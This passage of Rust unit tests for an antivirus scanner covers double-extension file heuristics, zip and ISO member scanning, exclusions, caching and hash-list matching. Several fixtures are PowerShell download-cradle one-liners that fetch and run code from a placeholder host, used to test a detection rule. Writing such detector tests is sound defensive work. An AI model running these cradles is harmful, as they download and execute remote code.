        let f = d.finding("av.scan", Path::new("eicar.com"), &r.sha256);
        for key in ["rule", "rule_source", "rule_author", "rule_license", "sha256", "path", "confidence"] {
            assert!(f.evidence.contains_key(key), "missing {key}");
        }
        let fix = f.fix.as_ref().unwrap();
        assert_eq!(fix.action_id, "av.quarantine");
        assert_eq!(fix.args["sha256"], r.sha256);
    }

    #[test]
    fn clean_data_and_starter_heuristics() {
        let e = starter();
        let mut s = e.scanner(ScanOptions::default());
        assert!(s.scan_bytes(Path::new("notes.txt"), b"hello world").detections.is_empty());

        let mut pe = b"MZ".to_vec();
        pe.extend_from_slice(&[0u8; 64]);
        let hit = s.scan_bytes(Path::new("invoice_8841.pdf.exe"), &pe);
        assert_eq!(hit.detections[0].info.rule, "KQ_Double_Extension_Executable");
        assert!(s.scan_bytes(Path::new("setup.exe"), &pe).detections.is_empty());
        // Windows' own "Recent items" shortcut for a picture is not a disguise.
        let lnk = b"L\0\0\0\x01\x14\x02\0";
        let recent = Path::new(r"C:\Users\a\AppData\Roaming\Microsoft\Windows\Recent\Screenshot 2026-11-05.png.lnk");
        assert!(s.scan_bytes(recent, lnk).detections.is_empty());
        // Nor is Word's shortcut to a document it is recovering, or a module of an npm package.
        let word = Path::new(r"C:\Users\a\AppData\Roaming\Microsoft\Word\Profile_20263129\Profile_2026.docx.lnk");
        assert!(s.scan_bytes(word, lnk).detections.is_empty());
        assert!(
            s.scan_bytes(Path::new(r"C:\p\node_modules\firebase-functions\lib\v2\index.doc.js"), b"exports.a = 1;").detections.is_empty()
        );
        for (path, data) in [
            (r"C:\Users\a\Downloads\Microsoft Word\Profile_2026.docx.lnk", &lnk[..]),
            (r"C:\Users\a\Downloads\invoice.doc.js", b"exports.a = 1;"),
            (r"C:\p\node_modules\x\invoice.doc.exe", &pe),
        ] {
            assert_eq!(s.scan_bytes(Path::new(path), data).detections[0].info.rule, "KQ_Double_Extension_Executable", "{path}");
        }
        assert_eq!(
            s.scan_bytes(Path::new(r"C:\Users\a\Downloads\photo.png.lnk"), lnk).detections[0].info.rule,
            "KQ_Double_Extension_Executable"
        );

        let ps = b"$c = New-Object Net.WebClient; IEX $c.DownloadString('http://example.invalid/a')";
        assert_eq!(s.scan_bytes(Path::new("a.ps1"), ps).detections[0].info.rule, "KQ_PowerShell_Download_Cradle");
    }

    #[test]
    fn unreadable_and_oversized_files_are_skipped() {
        let e = starter();
        let mut s = e.scanner(ScanOptions { max_size: 4, ..ScanOptions::default() });
        assert!(matches!(s.scan_path(Path::new("does/not/exist")), FileOutcome::Skipped { .. }));
        let dir = tempfile::tempdir().unwrap();
        let p = dir.path().join("big.bin");
        std::fs::write(&p, b"0123456789").unwrap();
        match s.scan_path(&p) {
            FileOutcome::Skipped { reason, .. } => assert!(reason.contains("larger")),
            other => panic!("{other:?}"),
        }
    }

    /// The pipeline end to end with fixed inputs: exclusions by path, hash
    /// and rule; detections inside a zip; the cache.
    #[test]
    fn pipeline_exclusions_members_and_cache() {
        let e = starter();
        let dir = tempfile::tempdir().unwrap();
        let cradle: &[u8] = b"IEX (New-Object Net.WebClient).DownloadString('http://example.invalid/a')";
        let ps1 = dir.path().join("a.ps1");
        std::fs::write(&ps1, cradle).unwrap();
        let zip = dir.path().join("bundle.zip");
        std::fs::write(
            &zip,
            crate::unpack::tests::zip_of(&[("docs/readme.txt", b"hi"), ("run.ps1", cradle)], zip::CompressionMethod::Deflated),
        )
        .unwrap();

        let base = ScanOptions::default();
        let report = |o: &ScanOptions, p: &Path| match e.scanner(o.clone()).scan_path(p) {
            FileOutcome::Scanned(r) => Some(r),
            FileOutcome::Skipped { .. } => None,
        };
        let r = report(&base, &zip).unwrap();
        assert_eq!(r.detections.len(), 1, "{:?}", r.detections);
        assert_eq!(r.detections[0].member.as_deref(), Some("bundle.zip/run.ps1"));
        assert_eq!(r.unpacked.as_ref().unwrap().members, 2);
        let f = r.detections[0].finding("av.scan.path", &r.path, &r.sha256);
        assert!(f.summary.contains("bundle.zip/run.ps1"), "{}", f.summary);

        let no_archives = ScanOptions { archives: false, ..base.clone() };
        assert!(report(&no_archives, &zip).unwrap().detections.is_empty());

        let with = |x: Exclusion| ScanOptions { exclusions: Arc::new(Exclusions::from_list(&[x])), ..base.clone() };
        assert!(report(&with(Exclusion::new(ExclusionKind::Path, &dir.path().to_string_lossy())), &ps1).is_none());
        assert!(report(&with(Exclusion::new(ExclusionKind::Hash, &sha256_hex(cradle))), &ps1).is_none());
        assert!(report(&with(Exclusion::new(ExclusionKind::Rule, "KQ_PowerShell_Download_Cradle")), &ps1).unwrap().detections.is_empty());

        // Cache: a clean file is recognised the second time, a changed one is read again.
        let clean = dir.path().join("clean.txt");
        std::fs::write(&clean, b"nothing to see").unwrap();
        let cached = ScanOptions { use_cache: true, ..base.clone() };
        assert!(!report(&cached, &clean).unwrap().cached);
        assert!(report(&cached, &clean).unwrap().cached);
        std::fs::write(&clean, cradle).unwrap();
        let again = report(&cached, &clean).unwrap();
        assert!(!again.cached && !again.detections.is_empty(), "a modified file is scanned again");
        assert!(!report(&cached, &clean).unwrap().cached, "a file with a detection is never cached");
    }

    #[test]
    fn motw_bypass_container_from_the_internet_is_suspicious() {
        let e = starter();
        let mut s = e.scanner(ScanOptions::default());
        let img = crate::unpack::tests::iso_with("INVOICE.LNK", b"L\0\0\0 harmless shortcut body");
        let mut r = FileReport::clean(Path::new("invoice.iso"), img.len() as u64, sha256_hex(&img));
        s.scan_members(&mut r, &img);
        assert!(r.detections.is_empty(), "not from the internet: {:?}", r.detections);
        let mut r = FileReport::clean(Path::new("invoice.iso"), img.len() as u64, sha256_hex(&img));
        r.zone = Some(3);
        s.scan_members(&mut r, &img);
        assert_eq!(r.detections.len(), 1);
        assert_eq!(r.detections[0].info.rule, "KQ_MOTW_Bypass_Container");
        assert_eq!(r.detections[0].info.confidence, Confidence::Suspicious);
    }

    #[test]
    fn known_bad_hash_list_matches() {
        let mut e = starter();
        let bad: &[u8] = b"some sample payload";
        e.set_iocs(IocSet::from_parts(Default::default(), [(sha256_hex(bad), "Test list".to_string())].into()));
        let r = e.scanner(ScanOptions::default()).scan_bytes(Path::new("x.bin"), bad);
        assert_eq!(r.detections[0].info.rule, "KQ_Known_Bad_File_Hash");
        assert_eq!(r.confidence(), Some(Confidence::Malicious));
    }
}
